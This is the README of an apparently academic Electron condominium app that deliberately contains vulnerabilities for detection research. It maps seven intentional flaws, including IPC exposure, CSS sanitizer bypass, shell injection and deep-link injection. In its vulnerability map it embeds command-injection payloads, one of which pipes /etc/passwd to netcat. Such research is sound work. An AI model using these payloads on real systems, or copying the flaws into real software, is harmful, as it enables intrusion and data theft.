# Condominium App — Electron vulnerability-detection test target

> **Warning:** This academic prototype intentionally contains security
> vulnerabilities for static-analysis and vulnerability-detection research.
> Do not use it in production or expose it to untrusted networks.

## Theme

A condominium management application with administration/resident chat,
document upload and archive, drag-and-drop import, and polls.

## Architecture

```text
condominium-app/
  package.json
  data/documents/
  src/
    main/
      main.js
      preload.js
    utility/
      faultProcessor.js
    renderer/
      index.html
      styles.css
      renderer.js
```

- `main.js`: Electron main process, BrowserWindow configuration, IPC handlers,
  custom `condo://` protocol handling, and remembered-session persistence.
- `preload.js`: exposes `window.condoAPI` through `contextBridge`. It includes
  fixed-channel wrappers and an intentionally broad `invoke()` passthrough.
- `faultProcessor.js`: utility process that converts basic Markdown-like
  input into HTML and applies the prototype's HTML/CSS filtering.
- `renderer.js`: user interface logic; it accesses application functionality
  through `window.condoAPI`.

The main window uses `contextIsolation: true`, `nodeIntegration: false`, and
`sandbox: true`. These settings are deliberately retained: the test cases
focus on the IPC handlers, preload bridge, deep-link handling, and packaging.

## Run

```bash
npm install
npm start
```

The login screen provides three demonstration profiles: Administration,
Resident, and Test / Debug Account. There are no real credentials.

To create a distributable package:

```bash
npm run package
```

The configured targets are AppImage (Linux), NSIS (Windows), and a directory
build (macOS).

## Vulnerability map

<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 4444 #">Urgent - See updated internal__regulations.txt</span>

test"; gnome-calculator; echo "

The project contains V1, V2, V3, V4, V6, and V7. V5 is intentionally omitted:
a convincing supply-chain compromise would require a compromised dependency
or a deliberately malicious package lifecycle script, which is outside this
prototype's intended scope.

### V1 — Web adversary: remote content in a privileged window

**Location:** `chat:openLinkPreview` in `main.js`, the link-preview scan in
`renderer.js`, and the shared preload in `preload.js`.

A chat link can be opened in a new `BrowserWindow`. That window loads
attacker-controlled HTTP(S) content while reusing the application's privileged
preload. The bridge exposes the generic `invoke()` method, and some IPC
handlers do not validate the sender. Consequently, remote content can attempt
to invoke those handlers.

**Demonstration outline:**
1. Serve a test HTML page from a local HTTP server. The page can attempt to
   call `window.condoAPI.invoke(...)`.
2. Send its URL in a chat message from the application.
3. Use the **Open in app** button beside the link.
4. Observe whether the remote page can reach IPC handlers that lack sender
   validation. For example, `poll:create` relies on the global session role
   rather than a session scoped to the calling window.

### V2 — Data adversary: CSS content injection

**Location:** `sanitizeStyleValue()` in `faultProcessor.js`.

The style filter removes `url()`/`attr()` before stripping CSS comments.
Because comments are removed after the first filtering step, a value that
splits a CSS function name with a comment can be reassembled after the
function-removal check. This is an intentionally flawed sanitization order.

### V3 — Data adversary: data-to-sink injection

**Location:** `chat:previewAttachment` and `docs:open` in `main.js`.

There are two separate paths:
- `chat:previewAttachment` interpolates the message's `data-ref` value into a
  shell command. The renderer checks whether the reference starts with a
  known filename, rather than requiring an exact match.
- `docs:open` passes a document path to `execFile()`. The prototype allows
  uploaded content to be stored in the documents directory and later opened.

The repository includes `data/documents/construction-work.sh` as a test
artifact. Only use it in an isolated lab environment.

### V4 — Link adversary: custom-protocol / deep-link injection

**Location:** `handleDeepLink()` and `registerProtocolHandler()` in `main.js`.

The application registers the `condo://` URL scheme. Deep links are received
from the operating system, rather than through an IPC call from the renderer.
The `condo://open-doc/<filename>` handler decodes a path and joins it to the
documents directory without applying `resolveSafePath()`. The
`condo://search?q=<term>` handler also interpolates the query into a shell
command.

**Demonstration outline:**
1. Register the protocol by running or packaging the application.
2. Trigger a `condo://open-doc/...` or `condo://search?...` URL from outside
   the application.
3. Observe the result notification in the application window.

Exact protocol registration behaviour depends on the operating system and
whether the application is running as a packaged build.

### V6 — Local adversary: packaging and runtime hardening

**Location:** the `build` section of `package.json`.

The project is packaged with `electron-builder`, but no Electron Fuses are
configured to disable features such as `RunAsNode` or
`EnableNodeCliInspectArguments`. The archive is also not protected by an
additional integrity-verification step in this configuration.

This case must be assessed against an actual packaged build; `npm start`
alone does not demonstrate packaged-runtime behaviour.

### V7 — Local adversary: unprotected remembered session

**Location:** `persistSession()`, `loadPersistedSession()`, and
`auth:autologin` in `main.js`; the Remember me checkbox in `index.html`.

When **Remember me on this device** is selected, the application writes the
profile name, role, and a demonstration token to a plaintext JSON file under
Electron's `userData` directory. The token is Base64-encoded, not encrypted.
The startup flow attempts to restore that session without requesting
credentials.

## Scope and safety

These vulnerabilities are intentional test cases, not recommended
implementation patterns. Run the application only in a disposable virtual
machine or another isolated test environment. Do not use real personal data,
credentials, or documents.
